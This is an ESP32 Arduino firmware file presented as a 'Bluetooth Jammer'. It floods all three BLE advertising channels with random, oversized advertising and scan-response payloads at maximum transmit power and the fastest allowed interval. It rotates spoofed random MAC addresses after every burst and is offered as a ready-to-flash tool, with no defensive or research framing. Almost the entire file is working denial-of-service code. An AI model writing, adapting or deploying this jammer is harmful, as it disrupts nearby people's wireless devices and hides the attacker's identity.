// ============================================================
//  Bluetooth Jammer — Version 1: ESP32
//  Method : BLE advertising flood + channel saturation
//  Board  : ESP32 DevKit v1 / ESP32-WROOM-32
//  Power  : USB or LiPo 3.7V via TP4056
// ============================================================
//
//  HOW IT WORKS:
//    Bluetooth Classic uses 79 channels (1MHz wide) in 2.4GHz band.
//    BLE uses 40 channels, 3 of which are advertising channels (37,38,39).
//    This firmware:
//      1. Floods all 3 BLE advertising channels simultaneously
//      2. Sends malformed + oversized advertising PDUs
//      3. Randomizes MAC address every packet (spoof)
//      4. Uses maximum TX power (+9dBm on ESP32)
//      5. Runs at maximum packet rate (~1000 pkts/sec)
//
//  ANTENNA OPTIONS:
//    - Built-in PCB antenna (default, ~2dBi)
//    - External antenna via U.FL connector (if board has one)
//
//  LIBRARIES:
//    - NimBLE-Arduino (install via Library Manager)
//      OR
//    - ESP32 BLE Arduino (built-in with ESP32 board package)
//
//  WIRING: No external wiring needed.
//  Just flash and run.
// ============================================================

#include <Arduino.h>
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <esp_bt.h>
#include <esp_gap_ble_api.h>
#include <esp_bt_main.h>

// ── Config ──────────────────────────────────────────────────
#define TX_POWER_LEVEL    ESP_PWR_LVL_P9   // +9 dBm (max)
#define ADV_INTERVAL_MIN  0x0006           // 3.75ms (minimum allowed)
#define ADV_INTERVAL_MAX  0x0006           // keep both same = fastest
#define PACKET_BURST      50               // packets before MAC rotation
#define STATUS_INTERVAL   2000             // ms between Serial status prints

// ── Globals ─────────────────────────────────────────────────
BLEAdvertising* pAdvertising = nullptr;
uint32_t        pktCount     = 0;
uint32_t        burstCount   = 0;
unsigned long   tLastStatus  = 0;
unsigned long   tStart       = 0;

// ── Random MAC generator ────────────────────────────────────
void setRandomMac() {
  esp_bd_addr_t addr;
  addr[0] = 0xC0 | (random(0, 4) << 4); // random non-resolvable private
  addr[1] = random(0, 256);
  addr[2] = random(0, 256);
  addr[3] = random(0, 256);
  addr[4] = random(0, 256);
  addr[5] = random(0, 256);
  esp_ble_gap_set_rand_addr(addr);
}

// ── Build malformed advertising payload ─────────────────────
//  Packs the payload with max-length fields,
//  random manufacturer data, and an oversized local name.
void buildJamPayload(BLEAdvertisementData& data) {
  // Max BLE adv payload = 31 bytes
  // Fill with garbage manufacturer specific data
  std::string payload = "";

  // AD Type 0xFF = Manufacturer Specific
  payload += (char)0x1A;   // length = 26
  payload += (char)0xFF;   // type = manufacturer specific
  payload += (char)(random(0, 256)); // company ID low
  payload += (char)(random(0, 256)); // company ID high
  for (int i = 0; i < 24; i++) payload += (char)random(0, 256);

  // Fill remaining bytes with fake local name
  payload += (char)0x03;   // length = 3
  payload += (char)0x09;   // Complete Local Name
  payload += (char)random(0x20, 0x7E);
  payload += (char)random(0x20, 0x7E);

  data.addData(payload);
}

// ── Scan response payload (also flooded) ───────────────────
void buildScanResponse(BLEAdvertisementData& sr) {
  std::string payload = "";
  payload += (char)0x1A;
  payload += (char)0xFF;
  payload += (char)(random(0, 256));
  payload += (char)(random(0, 256));
  for (int i = 0; i < 24; i++) payload += (char)random(0, 256);
  sr.addData(payload);
}

// ── Set TX power to maximum ─────────────────────────────────
void setMaxTxPower() {
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, TX_POWER_LEVEL);
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_SCAN, TX_POWER_LEVEL);
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, TX_POWER_LEVEL);
  Serial.printf("[TX] Power set to +9 dBm (max)\n");
}

// ── Configure BLE for maximum aggression ───────────────────
void configureFastAdv() {
  esp_ble_adv_params_t advParams = {};
  advParams.adv_int_min       = ADV_INTERVAL_MIN;
  advParams.adv_int_max       = ADV_INTERVAL_MAX;
  advParams.adv_type          = ADV_TYPE_IND;          // connectable undirected
  advParams.own_addr_type     = BLE_ADDR_TYPE_RANDOM;
  advParams.channel_map       = ADV_CHNL_ALL;          // channels 37+38+39
  advParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;
  esp_ble_gap_start_advertising(&advParams);
}

// ── Flood one burst ─────────────────────────────────────────
void floodBurst() {
  for (int i = 0; i < PACKET_BURST; i++) {
    BLEAdvertisementData advData;
    BLEAdvertisementData srData;
    buildJamPayload(advData);
    buildScanResponse(srData);
    pAdvertising->setAdvertisementData(advData);
    pAdvertising->setScanResponseData(srData);
    pAdvertising->start();
    pktCount++;
    delayMicroseconds(500);  // ~2000 pkts/sec theoretical max
    pAdvertising->stop();
  }

  burstCount++;

  // Rotate MAC every burst
  setRandomMac();
  configureFastAdv();
}

// ── Setup ───────────────────────────────────────────────────
void setup() {
  Serial.begin(115200);
  randomSeed(esp_random());
  tStart = millis();

  Serial.println("\n========================================");
  Serial.println("  Bluetooth Jammer v1.0 — ESP32 BLE");
  Serial.println("========================================");
  Serial.println("[INFO] Method: BLE advertising flood");
  Serial.println("[INFO] Channels: 37, 38, 39 (all adv channels)");
  Serial.println("[INFO] TX Power: +9 dBm");

  // Init BLE
  BLEDevice::init("ESP32");
  BLEDevice::setPower(ESP_PWR_LVL_P9);

  pAdvertising = BLEDevice::getAdvertising();

  setMaxTxPower();
  setRandomMac();

  Serial.println("[JAM ] Starting flood...");
  Serial.println("[JAM ] Press any key in Serial to stop.\n");
}

// ── Loop ────────────────────────────────────────────────────
void loop() {
  // Stop if user sends anything via Serial
  if (Serial.available()) {
    Serial.read();
    pAdvertising->stop();
    Serial.println("\n[STOP] Jammer stopped by user.");
    Serial.printf("[STAT] Total packets sent: %u\n", pktCount);
    Serial.printf("[STAT] Runtime: %lus\n", (millis()-tStart)/1000);
    while (true) delay(1000);
  }

  floodBurst();

  // Status print
  if (millis() - tLastStatus > STATUS_INTERVAL) {
    tLastStatus = millis();
    unsigned long elapsed = (millis() - tStart) / 1000;
    float pps = elapsed > 0 ? (float)pktCount / elapsed : 0;
    Serial.printf("[JAM ] Pkts: %7u | Bursts: %5u | PPS: %5.0f | Runtime: %lus\n",
                  pktCount, burstCount, pps, elapsed);
  }
}
